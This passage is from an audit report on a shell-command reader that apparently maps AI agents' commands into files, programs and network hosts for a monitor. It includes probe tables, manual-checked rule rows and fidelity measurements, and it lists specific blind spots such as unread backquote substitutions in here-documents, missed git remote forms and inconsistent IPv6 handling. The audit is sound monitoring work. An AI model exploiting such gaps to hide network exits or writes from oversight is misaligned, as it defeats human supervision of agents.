| `cat 3<> data.txt` | {'progs': ['cat'], 'reads': ['/w/data.txt'], 'skipped': {'not_pathish': 2}, 'parser': 'fallback'} | FAIL | tree-sitter reader rejects it; fallback reads '<' '>' as words; POSIX 2.7.7 opens read-write: no write drawn |
| `find . -name x` | {'progs': ['find'], 'skipped': {'not_pathish': 1}, 'parser': 'reader'} | FAIL | '.' dropped |
| `ls .` | {'progs': ['ls'], 'skipped': {'not_pathish': 1}, 'parser': 'reader'} | FAIL | '.' dropped |
| `cp a.txt .` | {'progs': ['cp'], 'reads': ['/w/a.txt'], 'skipped': {'not_pathish': 1}, 'parser': 'reader'} | FAIL | target '.' dropped |
| `if [ -f x ]; then\n  cat <<EOF\n  y\nEOF\nfi` | {'progs': ['[', 'cat'], 'searched': ['/w/x'], 'parser': 'reader'} | pass |  |
| `for i in $(seq 3); do echo $i; done` | {'progs': ['echo', 'seq'], 'parser': 'reader'} | pass |  |
| `cat a.txt \|& tee b.txt` | {'progs': ['cat', 'tee'], 'reads': ['/w/a.txt'], 'writes': ['/w/b.txt'], 'parser': 'reader'} | pass |  |
| `{ cat a.txt; rm b.txt; } > out.txt` | {'progs': ['cat', 'rm'], 'reads': ['/w/a.txt'], 'writes': ['/w/out.txt'], 'deleted': ['/w/b.txt'], 'parser': 'reader'} | pass |  |
| `python3 x.py && node y.js && ruby z.rb` | {'progs': ['node', 'python3', 'ruby'], 'executed': ['/w/x.py', '/w/y.js', '/w/z.rb'], 'parser': 'reader'} | pass |  |
| `perl -e 'print 1' a.txt` | {'progs': ['perl'], 'parser': 'reader'} | pass |  |
| `bash script.sh arg1` | {'progs': ['bash'], 'executed': ['/w/script.sh'], 'parser': 'reader'} | pass |  |
| `sh ./s.sh` | {'progs': ['sh'], 'executed': ['/w/s.sh'], 'parser': 'reader'} | pass |  |
| `zsh -lc 'curl https://z.example'` | {'progs': ['curl', 'zsh'], 'fetches': ['z.example'], 'fetched_known': ['z.example'], 'parser': 'reader'} | pass |  |
| `cmp -i 5 a.bin b.bin` | {'progs': ['cmp'], 'writes': ['/w/a.bin', '/w/b.bin'], 'parser': 'reader'} | FAIL | precedence bug in the sed -i test: both files drawn as written |
| `xargs -I NAME rm NAME` | {'progs': ['rm'], 'deleted': ['/w/NAME'], 'parser': 'reader'} | FAIL | NAME is the replace string (POSIX xargs -I); drawn as deleting ./NAME |
| `node -c app.js` | {'progs': ['node'], 'executed': ['/w/app.js'], 'parser': 'reader'} | FAIL | node -c only checks syntax; drawn as executed |
| `ack -t perl foo lib` | {'progs': ['ack'], 'searched': ['/w/foo', '/w/lib'], 'parser': 'reader'} | FAIL | ack -t TYPE takes a value; 'perl' taken as the pattern |
| `xh --curl post a.example/api name=x` | {'progs': ['xh'], 'sends': ['a.example'], 'parser': 'reader'} | FAIL | xh --curl prints a curl command, sends nothing; drawn as a send |
| `rsync -av --backup-dir old src/ box.example:/d` | {'progs': ['rsync'], 'reads': ['/w/old', '/w/src'], 'sends': ['box.example'], 'parser': 'reader'} | FAIL | --backup-dir value drawn as a source sent |
| `base64 -i in.bin -o out.txt` | {'progs': ['base64'], 'reads': ['/w/in.bin', '/w/out.txt'], 'parser': 'reader'} | FAIL | macOS base64 -o writes; drawn as read (dialect) |
| `deno app.ts` | {'progs': ['deno'], 'skipped': {'subcommand_not_script': 1}, 'parser': 'reader'} | FAIL | deno: the run subcommand is optional; skipped |
| `pwsh -file script.ps1` | {'progs': ['pwsh'], 'executed': ['/w/ile', '/w/script.ps1'], 'parser': 'reader'} | FAIL | pwsh parameters are case-insensitive; '/w/ile' drawn as executed |
| `unset -f build` | {'progs': ['unset'], 'assigned': {'build': None}, 'parser': 'reader'} | FAIL | -f names a function; recorded as a variable unset |
| `sort --out out.txt in.txt` | {'progs': ['sort'], 'reads': ['/w/in.txt', '/w/out.txt'], 'parser': 'reader'} | FAIL | glibc allows unique abbreviations; out.txt drawn as read |
| `xxd -len 16 in.bin` | {'progs': ['xxd'], 'writes': ['/w/in.bin'], 'skipped': {'not_pathish': 1}, 'parser': 'reader'} | FAIL | single-dash long option split; input drawn as written |
| `doas -C /etc/doas.conf rm x.txt` | {'progs': ['rm'], 'deleted': ['/w/x.txt'], 'parser': 'reader'} | FAIL | doas -C: 'No command is executed'; drawn as deleting x.txt |
| `kubectl --context prod apply -f app.yaml` | {'progs': ['kubectl'], 'parser': 'reader'} | FAIL | 'prod' taken as the sub-command; nothing drawn |

## 4. Table rows against the manuals

Done by four sub-helpers (each opened the saved copies under kavach-data/standards/mapper-rules-sources/ or the
official page, quoted the sentence, and ran every contradicted example through the reader). I re-ran 21 of their
contradicted examples myself (sudo -e, env -S, sh -c -e, doas -C, xargs -I, node -c, deno app.ts, pwsh -file,
unset -f, cmp -i, ack -t, sort --out, xxd -len, base64 -i/-o, `3<>`, find ., curl --output-dir, rsync
--backup-dir, xh --curl, kubectl --context, git host:path): all 21 reproduced. The full row tables are in the
appendix (section 9).

| group | rows | SUPPORTED | PARTLY | NOT IN MANUAL | CONTRADICTED | rows citing no source |
|---|---|---|---|---|---|---|
| A wrappers, runners, interpreters, shellread readings, eval | 94 | 31 | 42 | 1 | 20 | 1 |
| B option tables of file/text programs, `_split_args` | 102 | 54 | 30 | 3 | 15 | 74 |
| C network and remote programs (tables and readings) | 73 | 31 | 34 | 1 | 7 | 25 |
| D program lists, per-program file readings, redirections, path shape tests | 118 | 82 | 16 | 7 | 13 | 62 |
| **total** | **387** | **198** | **122** | **12** | **55** | **162** |

So 198 of 387 rows (51%) say what their manual says; 55 (14%) say something the manual contradicts; 162 rows
(42%) carry no `[src]` at all (almost all in VALUE_OPTS, PATTERN_OPTS, FILE_READ_OPTS / FILE_WRITE_OPTS, the
redirection reading, cd/unset, and the shape tests). Row counts are not comparable with the earlier audits (they
cut rows differently).

Earlier audit (docs/audit-sources-D-interpreters-shell.md, 2 Dec: 105 rows, 53 / 34 / 11 / 7): its 7
contradicted rows, re-checked by probe today:
* here-string to an interpreter (#8): FIXED (`bash <<< 'curl ..'`, `python3 - <<< ".."` read).
* `eval` (#16): FIXED.
* C-style `for (( ))` header substitution (#48): FIXED.
* unquoted here-document body (#66): PARTLY fixed: `$( )` is read, a BACKQUOTE substitution in the body is still
  not read (`cat <<EOF` / `` `curl http://bq.example` `` / `EOF` gives nothing), although shellread's docstring says
  backquotes are read.
* backslash inside double quotes (#75): FIXED for the value; the word is then dropped by `is_pathish` (a
  backslash is in `_PATH_BAD`), e.g. `cat "C:\dir\a.txt"`.
* `${x:-$(cmd)}` (#83): FIXED for `:-`; the pattern forms (`${X#$(..)}`, `${X%%..}`) are still not read (helper A).
* `coproc` (#105): FIXED.
Its 11 NOT FOUND rows: the wrapper, runner, deno/bun, URL-shape and assignment-name rows now cite a source (and
the sub-helpers found several of those rows still wrong, e.g. pixi run, hatch run, yarn exec, bunx, deno); the
URL-argument rule, the 8-round cap and the node/perl quote rule were removed; the program-name shape test was
replaced by POSIX 2.9.1.1. The 4 Dec "mapper-rules-fix" report says all 34 contradicted rows of the 598-row
audit were fixed or outside the Mapper; that held for the rows it listed, but today's row-by-row check finds 55
contradicted rows, most of them in rows that audit never listed (the uncited option tables, the dialect options,
the option-reading of wrappers and runners).

## 5. Consistency: the same idea computed in more than one place

1. **Is this a host?** Six tests, not one.
   - `_text_hosts`, `_literal_hosts`, `whole_value_host`, `_login_host`, `_remote_host`, `_git_remote_host`,
     `_name_host` apply `_HOST_OK` (RFC 1123-shaped name, digits and dots).
   - `_urls` (curl, wget, aria2c) and `_whole_urls` (git, unknown programs, functions, kubectl -f) do NOT: they
     take `host_of()` as is. Result: `{server}`, `%s` and the empty host `?` are drawn as hosts by curl/wget, but
     the same URL in an assignment (`whole_value_host`) or in a file (`staged_hosts`) gives no host.
   - IPv6: `_urls` draws `::1`, `2001:db8::1`; every `_HOST_OK` test rejects them (`:` not allowed), so
     `U=http://[::1]/x` assigned gives host None while `curl http://[::1]/x` gives `::1`.
   - The placeholder research's finding (`{server}`, `%s` disagree) is confirmed.
2. **Which scp-like remote form?** Three regexes: `_REMOTE` (scp, rsync: `user@` optional), `_SCP_SPEC` (git
   push/clone/fetch: `user@` REQUIRED), `_git_remote_host` (git remote add: `user@` optional, also `ssh://`,
   `git://`). So `git remote add up host.example:r.git` stages `host.example`, but `git clone host.example:r.git`
   and `git push ssh://git@host.example/r.git` draw nothing.
3. **Which URL schemes?** `URL_RE` / `_WHOLE_URL`: http, https, ftp, ws, wss. `_git_remote_host` adds ssh:// and
   git://; `_login_host` and `_remote_host` accept any `scheme://` or `scp://`, `rsync://`, `sftp://`. curl's
   other schemes (e.g. `scp://`, `sftp://`, `smtp://`, `telnet://`, `dict://` in curl(1)) are not read by curl's
   branch.
4. **Which file is written?**
   - Shell: `Effects.writes` (+ `staged_writes` in `written_paths()`), minus `attribute_only_writes` for Sigma.
   - Write/Edit tools: agentmap reads `file_path` / `file_paths` from adapters' canonical input; for Edit text
     it calls the OLD `toolshape.write_of` (24 Nov key lists) - a second key table beside adapters.py's.
   - Python: `python -c` writes come from `_python_open_writes` (built-in `open` only), while the ministers'
     Python reader `kavach/py_effects.py` (24 Nov core) reads more (os.open, pathlib, shutil, csv ...). The map
     and the ministers therefore disagree on what a Python program writes.
   - `written_paths()` returns a set for "reader+fallback+partial" reads; only "" / "failed" give None.
5. **Which variables are known?** `_Ctx.vars` (any written-out value) is used ONLY where a host is read
   (`expand`, `expand_all`); `Effects.assigned` keeps only values that are one whole URL (None otherwise);
   `exported_values()` re-reads the text with its own rules for Python programs. So `F=out.txt; echo > "$F"`:
   vars has F, assigned has F=None, the write is skipped as dynamic.
6. **What runs?** `progs` holds base names of: real programs, shell builtins (echo, export, eval, source, `.`,
   `[`, unset), and wrapped programs without their wrapper. `executed` holds script paths. A program run by path
   is drawn executed unless it starts with /usr/, /bin/, /sbin/, /opt/homebrew/, /usr/local/bin/ (no source;
   `/usr/` already covers `/usr/local/bin/`). Builtins and processes are not told apart.
7. **Loopback.** The Mapper has no loopback test at all; `localhost`, `127.0.0.1`, `::1` are drawn as ordinary
   hosts. Any loopback decision is made outside the Mapper (not audited here), so it must use one stated test
   (Python `ipaddress.is_loopback` plus the name `localhost`, RFC 6761 6.3) on the Mapper's strings; the IPv6
   disagreement in item 1 would make `[::1]` behave differently by program.
8. **Tool names.** Two tables name tools: adapters.py (`CLAUDE_MAP`, `GENERIC_MAP`, `NO_EFFECT`,
   `COMMAND_TOOLS`; 91% 30 Nov text) and the Clerk's `clerk_tool_map.json` via toolshape (`is_terminal`).
   agentmap uses both (toolshape for "is this a terminal", adapters for everything else). MCP tools keep only the
   server name; their arguments are read for whole-URL exits only, never for file paths.

## 6. Fidelity claims: what was measured, and what it does not show

| claim | measured how | what it shows | what it does not show |
|---|---|---|---|
| live map = map rebuilt afterwards, 9,901 of 9,901 sessions; 19,882 of 19,905 sub-agents with a parent | mapper-live 7288c16, run replay-full-d, 2-3 Dec, SWE-chat practice-half sessions (docs/mapper-live-report.md; NUMBER-AUDIT problem 8) | the live and offline drawers agree with EACH OTHER | nothing about whether either reads a command correctly; older Mapper (before nc/ncat/socat, staged edges, map union, the 4 Dec rule fixes) |
| exits: S1 97.47% of map exits are real (193/198), S2 96.57% of real exits on the map | mapper-exits-strict, 2 Dec, 400-item unopened final sample, two labellings (99.0% agreement) | hosts the map draws are mostly real exits | S2 counts only real exits that Kavach's own reading names (a shared blind spot is invisible); measured before the 4-5 Dec changes; files, programs and writes were not measured at all |
| clean-up: junk command nodes J0 = 0; reader gives a full tree for 514,032 of 514,675 commands | mapper-clean 0084d11, 1 Dec, 9,901 sessions | the tree-sitter reader accepts almost every command | "parsed" is not "read correctly"; today's 55 contradicted rows all come from fully parsed commands |
| "live = offline" and "0 verdicts changed" after the 4 Dec rule fixes (275 + 1,323 MonitoringBench units; 546 SWE-chat sessions) | docs/mapper-rules-fix-report.md | the fixes did not break agreement or move verdicts | per the brief, "0 changed" is not a success check |
| tests: tests/test_mapper_rules_fix.py etc. | unit tests | the cited rows behave as their authors read them | rows with no `[src]` (162) and the 55 contradicted rows were never given a positive / twin test from the manual |

To re-measure on the frozen version (not run here): (1) the 147 probes of section 3 plus one positive and one
benign twin from the manual for every row of section 9, as a test file; (2) live = offline and exits S1/S2 on the
frozen commit, same samples, reported beside the 2-3 Dec numbers; (3) a new FILE fidelity measure (writes and
executed paths, the TargetFilename the Sigma evaluator will use) with its own plan and labelled sample - none
exists; (4) the share of calls whose parser is not "reader" and the skip reasons, so the "cannot see" rate is known.
